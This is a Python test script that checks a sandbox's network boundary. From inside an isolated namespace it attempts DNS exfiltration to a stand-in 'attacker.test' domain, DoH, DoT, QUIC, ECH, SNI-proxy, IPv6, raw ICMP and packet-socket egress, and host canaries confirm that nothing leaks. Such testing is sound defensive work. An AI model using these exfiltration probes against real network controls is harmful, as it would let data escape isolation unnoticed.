#!/usr/bin/env python3
"""v3 threat coverage: egress vectors against the private compute boundary.

Each case is a real client attempt made from inside a `sdn-prv-<session>` private
namespace (loopback only, host deny table installed before the workload starts):
IPv6, DNS / DNS-exfil, DoH, DoT, QUIC (HTTP/3), ECH, and the L7 SNI / Host proxy
path via the node gateway. Every attempt must be blocked by the boundary and a
host-side canary must see zero connections.

The same vectors at the compat boundary (a proxy that *does* exist) are covered by
tests/matrix.py (23/23): ech_present deny, DoH to an IP denied, DoT 853 denied,
UDP 443 denied, IPv6 denied, DNS binding enforced.
"""
import json
import os
import socket
import subprocess
import sys
import threading
import time
import urllib.error
import urllib.request

REPO = os.environ.get("REPO", "/home/boxd/egress/repo/boxd-egress-testbed")
AGENT = "http://127.0.0.1:8091"
TOKEN = "threat-token-1"
STATE = "/var/lib/sdn"
SESSION = "thr1"
HOST_IP = os.environ.get("HOST_IP", "10.46.203.232")
CANARY_TCP = 9443
CANARY_UDP = 9453


def call(method, path, body=None, token=TOKEN, timeout=20):
    req = urllib.request.Request(AGENT + path, method=method,
                                 data=json.dumps(body).encode() if body is not None else None,
                                 headers={"Content-Type": "application/json"} if body is not None else {})
    if token:
        req.add_header("Authorization", "Bearer " + token)
    try:
        with urllib.request.urlopen(req, timeout=timeout) as r:
            return r.status, json.loads(r.read().decode(errors="replace"))
    except urllib.error.HTTPError as e:
        return e.code, {"error": e.read().decode()[:200]}


class Canary:
    """Host-side listeners: any connection arriving here is a leak."""

    def __init__(self):
        self.tcp_hits = []
        self.udp_hits = []
        self.stop = threading.Event()
        self.socks = []
        for kind, port in (("tcp", CANARY_TCP), ("udp", CANARY_UDP)):
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM if kind == "tcp" else socket.SOCK_DGRAM)
            s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
            s.bind(("0.0.0.0", port))
            if kind == "tcp":
                s.listen(8)
            self.socks.append((kind, s))

    def run(self):
        threads = [threading.Thread(target=self._tcp, daemon=True), threading.Thread(target=self._udp, daemon=True)]
        for t in threads:
            t.start()
        return self

    def _tcp(self):
        s = self.socks[0][1]
        s.settimeout(0.5)
        while not self.stop.is_set():
            try:
                c, a = s.accept()
                self.tcp_hits.append(a[0])
                c.close()
            except Exception:
                pass

    def _udp(self):
        s = self.socks[1][1]
        s.settimeout(0.5)
        while not self.stop.is_set():
            try:
                d, a = s.recvfrom(4096)
                self.udp_hits.append((a[0], len(d)))
            except Exception:
                pass

    def close(self):
        self.stop.set()
        for _, s in self.socks:
            try:
                s.close()
            except Exception:
                pass


PROBE = r'''
import json, pathlib, socket, struct

out = {"cases": {}}


def tcp_case(name, ip, port, payload=None):
    fam = socket.AF_INET6 if ":" in ip else socket.AF_INET
    s = socket.socket(fam, socket.SOCK_STREAM)
    s.settimeout(2)
    try:
        s.connect((ip, port))
        if payload:
            s.sendall(payload)
            out["cases"][name] = "CONNECTED"
        else:
            out["cases"][name] = "CONNECTED"
    except Exception as e:
        out["cases"][name] = "blocked:" + type(e).__name__ + ":" + str(getattr(e, "errno", ""))
    finally:
        s.close()


def udp_case(name, ip, port, payload):
    fam = socket.AF_INET6 if ":" in ip else socket.AF_INET
    s = socket.socket(fam, socket.SOCK_DGRAM)
    s.settimeout(2)
    try:
        s.sendto(payload, (ip, port))
        try:
            s.recvfrom(512)
            out["cases"][name] = "REPLIED"
        except Exception as e:
            out["cases"][name] = "sent_no_reply:" + type(e).__name__ + ":" + str(getattr(e, "errno", ""))
    except Exception as e:
        out["cases"][name] = "blocked:" + type(e).__name__ + ":" + str(getattr(e, "errno", ""))
    finally:
        s.close()


def dns_query(name):
    q = struct.pack("!HHHHHH", 0x1234, 0x0100, 1, 0, 0, 0)
    for label in name.split("."):
        b = label.encode()
        q += bytes([len(b)]) + b
    return q + b"\x00" + struct.pack("!HH", 1, 1)


def quic_initial():
    # long header, fixed bit, type=Initial, version 1, DCID 8, SCID 0, empty token, length
    hdr = bytes([0xc3]) + struct.pack("!I", 1) + bytes([8]) + b"\x01\x02\x03\x04\x05\x06\x07\x08"
    hdr += bytes([0]) + bytes([0]) + bytes([0x40, 0x64]) + bytes(100)
    return hdr + bytes(1100)


def tls_client_hello(sni, ech=False):
    exts = b""
    if sni:
        n = sni.encode()
        entry = bytes([0]) + struct.pack("!H", len(n)) + n
        body = struct.pack("!H", len(entry)) + entry
        exts += struct.pack("!HH", 0, len(body)) + body
    if ech:
        payload = b"\x00" * 32
        exts += struct.pack("!HH", 0xfe0d, len(payload)) + payload
    hs = bytes([0x03, 0x03]) + bytes(32) + bytes([0]) + struct.pack("!H", 2) + b"\x13\x01" + bytes([1, 0])
    hs += struct.pack("!H", len(exts)) + exts
    hs = bytes([1]) + struct.pack("!I", len(hs))[1:] + hs
    rec = bytes([0x16, 0x03, 0x01]) + struct.pack("!H", len(hs)) + hs
    return rec


q = dns_query("exfil.attacker.test")
long_q = dns_query(("a" * 63 + "." + "b" * 63 + ".") + "attacker.test")

# DNS exfil / plain DNS
udp_case("dns_udp_53_external", "8.8.8.8", 53, q)
udp_case("dns_udp_53_gateway", "10.210.0.254", 53, q)
udp_case("dns_exfil_long_label", "10.210.0.254", 53, long_q)
tcp_case("dns_tcp_53_external", "8.8.8.8", 53, struct.pack("!H", len(q)) + q)

# DoH (HTTPS to a resolver IP and to a host-local DoH mock)
tcp_case("doh_1111_443", "1.1.1.1", 443, tls_client_hello("cloudflare-dns.com"))
tcp_case("doh_host_mock_8445", "HOST_IP", 8445, tls_client_hello("doh.lab.test"))

# DoT
tcp_case("dot_853", "9.9.9.9", 853, tls_client_hello("dns.quad9.net"))

# QUIC / HTTP3 (UDP 443): a real Initial-shaped long-header packet
udp_case("quic_initial_udp443", "198.51.100.10", 443, quic_initial())
udp_case("quic_initial_gateway_443", "10.210.0.254", 443, quic_initial())

# ECH and the L7 SNI/Host proxy path (the node gateway is the SDN egress point)
tcp_case("ech_clienthello_gateway_443", "10.210.0.254", 443, tls_client_hello("allowed.lab.test", ech=True))
tcp_case("sni_proxy_gateway_443", "10.210.0.254", 443, tls_client_hello("allowed.lab.test"))
tcp_case("http_host_proxy_gateway_80", "10.210.0.254", 80,
         b"GET / HTTP/1.1\r\nHost: allowed.lab.test\r\nConnection: close\r\n\r\n")
tcp_case("sni_proxy_host_canary", "HOST_IP", 9443, tls_client_hello("allowed.lab.test"))

# IPv6: global, resolver, link-local, IPv4-mapped
tcp_case("ipv6_tcp_443", "2001:db8::1", 443, tls_client_hello("allowed.lab.test"))
udp_case("ipv6_dns_53", "2606:4700:4700::1111", 53, q)
tcp_case("ipv6_linklocal", "fe80::1", 443)
tcp_case("ipv4_mapped_v6_tcp_443", "::ffff:198.51.100.10", 443)

# raw socket / icmp
try:
    s = socket.socket(socket.AF_INET, socket.SOCK_RAW, socket.IPPROTO_ICMP)
    try:
        s.sendto(b"\x08\x00\x00\x00\x00\x01\x00\x01", ("10.210.0.254", 0))
        out["cases"]["icmp_raw"] = "SENT"
    except Exception as e:
        out["cases"]["icmp_raw"] = "blocked:" + type(e).__name__ + ":" + str(getattr(e, "errno", ""))
    s.close()
except Exception as e:
    out["cases"]["icmp_raw"] = "blocked:" + type(e).__name__ + ":" + str(getattr(e, "errno", ""))

try:
    s = socket.socket(socket.AF_PACKET, socket.SOCK_RAW)
    try:
        s.bind(("eth0", 0))
        out["cases"]["packet_socket_host_nic"] = "BOUND"
    except Exception as e:
        out["cases"]["packet_socket_host_nic"] = "blocked:" + type(e).__name__ + ":" + str(getattr(e, "errno", ""))
    s.close()
except Exception as e:
    out["cases"]["packet_socket_host_nic"] = "blocked:" + type(e).__name__ + ":" + str(getattr(e, "errno", ""))

# boundary invariants observed from inside
out["ifaces"] = [n for _, n in socket.if_nameindex()]
try:
    routes4 = [l for l in pathlib.Path("/proc/net/route").read_text().splitlines()[1:] if l.strip()]
except Exception:
    routes4 = []
try:
    routes6 = [l for l in pathlib.Path("/proc/net/ipv6_route").read_text().splitlines() if l.strip()]
except Exception:
    routes6 = []
try:
    v6 = pathlib.Path("/proc/net/if_inet6").read_text().splitlines()
except Exception:
    v6 = []
out["routes4"] = len(routes4)
out["routes6"] = routes6
out["v6_addrs"] = v6
pathlib.Path("../snapshot/threat.json").write_text(json.dumps(out))
'''


def main():
    res = {"ts": time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime()), "cases": []}

    def record(group, name, expected, observed, passed, deny_source, evidence=""):
        res["cases"].append({"group": group, "name": name, "expected": expected, "observed": observed,
                             "pass": bool(passed), "deny_source": deny_source, "evidence": str(evidence)[:300]})
        print(f"{'ok  ' if passed else 'FAIL'} [{group}] {name}: {observed} ({deny_source})", flush=True)

    subprocess.run(["pkill", "-f", "sdnbin --mode agent"], capture_output=True)
    time.sleep(0.3)
    env = os.environ.copy()
    env["SDN_AUTH_TOKEN"] = TOKEN
    agent = subprocess.Popen([os.path.join(REPO, "sdn", "sdnbin"), "--mode", "agent", "--node", "egress-a",
                              "--listen", "0.0.0.0:8091", "--repo", REPO], env=env,
                             stdout=open("/tmp/sdn_v3_threat_agent.log", "w"), stderr=subprocess.STDOUT)
    time.sleep(0.8)

    canary = Canary().run()

    sess_dir = os.path.join(STATE, "sessions", "sdn-" + SESSION)
    import shutil
    shutil.rmtree(sess_dir, ignore_errors=True)

    code, st = call("POST", "/private/start", {"session": SESSION, "argv": ["python3", "-c", PROBE.replace("HOST_IP", HOST_IP)]})
    out_file = os.path.join(sess_dir, "snapshot", "threat.json")
    att = {}
    for _ in range(80):
        if os.path.exists(out_file):
            try:
                att = json.loads(open(out_file).read())
            except Exception:
                pass
            break
        time.sleep(0.25)

    # ---------------- vectors ----------------
    vectors = [
        ("dns_udp_53_external", "DNS exfil via an external resolver (UDP 53)", "netns"),
        ("dns_udp_53_gateway", "DNS through the node gateway (UDP 53)", "netns"),
        ("dns_exfil_long_label", "DNS exfil in a 63-char QNAME label", "netns"),
        ("dns_tcp_53_external", "DNS over TCP 53", "netns"),
        ("doh_1111_443", "DNS over HTTPS to 1.1.1.1", "netns"),
        ("doh_host_mock_8445", "DNS over HTTPS to a host-local DoH mock", "netns"),
        ("dot_853", "DNS over TLS 853", "netns"),
        ("quic_initial_udp443", "QUIC/HTTP3 Initial to a public IP", "netns"),
        ("quic_initial_gateway_443", "QUIC/HTTP3 Initial to the node gateway", "netns"),
        ("ech_clienthello_gateway_443", "TLS ClientHello with ECH to the gateway", "netns"),
        ("sni_proxy_gateway_443", "L7 SNI proxy path to the gateway:443", "netns"),
        ("http_host_proxy_gateway_80", "L7 Host-header proxy path to the gateway:80", "netns"),
        ("sni_proxy_host_canary", "L7 SNI path to a host canary listener", "netns"),
        ("ipv6_tcp_443", "IPv6 TCP to 2001:db8::1:443", "netns"),
        ("ipv6_dns_53", "IPv6 DNS UDP 53", "netns"),
        ("ipv6_linklocal", "IPv6 link-local TCP", "netns"),
        ("ipv4_mapped_v6_tcp_443", "IPv4-mapped IPv6 TCP", "netns"),
        ("icmp_raw", "ICMP via a raw socket", "netns"),
        ("packet_socket_host_nic", "AF_PACKET raw socket bound to the host NIC", "netns"),
    ]
    for key, desc, src in vectors:
        got = att.get("cases", {}).get(key, "missing")
        blocked = got.startswith("blocked") or got == "sent_no_reply:timeout"
        record("vector", key, f"blocked ({desc})", got, blocked, src, got)

    # ---------------- boundary invariants ----------------
    code, st = call("GET", f"/private/status?session={SESSION}")
    record("boundary", "netns_interfaces_lo_only", ["lo"], st.get("interfaces"),
           st.get("interfaces") == ["lo"], "netns", st.get("interfaces"))
    record("boundary", "deny_installed_before_start", True, st.get("deny_before_start"),
           st.get("deny_before_start") is True, "nftables", {"deny_ms": st.get("deny_installed_ms"), "start_ms": st.get("started_ms")})
    block = st.get("block", "")
    nft = subprocess.run(["nft", "list", "table", "ip", "sdnpriv"], capture_output=True, text=True).stdout
    in_input = f"ip saddr {block}" in nft and "drop" in nft
    record("boundary", "host_deny_covers_session_block", block, block if in_input else "missing", in_input, "nftables",
           [l.strip() for l in nft.splitlines() if block in l])
    record("boundary", "no_v4_routes_inside_netns", 0, att.get("routes4"), att.get("routes4") == 0, "netns", att.get("routes4"))
    v6addrs = [l.split() for l in (att.get("v6_addrs") or []) if l.split()]
    v6devs = [f[5] for f in v6addrs]
    record("boundary", "no_global_v6_address", ["lo/::1 only"], v6devs,
           all(d == "lo" for d in v6devs), "netns", [l[0].strip() + " " + l[5] for l in v6addrs])
    record("boundary", "probe_inside_is_this_netns", "lo only", att.get("ifaces"), att.get("ifaces") == ["lo"], "netns", att.get("ifaces"))

    # ---------------- host canary ----------------
    time.sleep(0.3)
    canary.close()
    record("canary", "host_tcp_canary_zero_hits", 0, len(canary.tcp_hits), len(canary.tcp_hits) == 0, "netns", canary.tcp_hits)
    record("canary", "host_udp_canary_zero_hits", 0, len(canary.udp_hits), len(canary.udp_hits) == 0, "netns", canary.udp_hits)

    call("POST", "/private/stop", {"session": SESSION})
    agent.terminate()

    passed = sum(1 for c in res["cases"] if c["pass"])
    res["passed"] = passed
    res["total"] = len(res["cases"])
    out = os.path.join(REPO, "results", "sdn_v3_threat.json")
    with open(out, "w") as f:
        json.dump(res, f, indent=2)
    print(f"\n{passed}/{res['total']} threat cases matched expectation")
    sys.exit(0 if passed == res["total"] else 1)


if __name__ == "__main__":
    main()
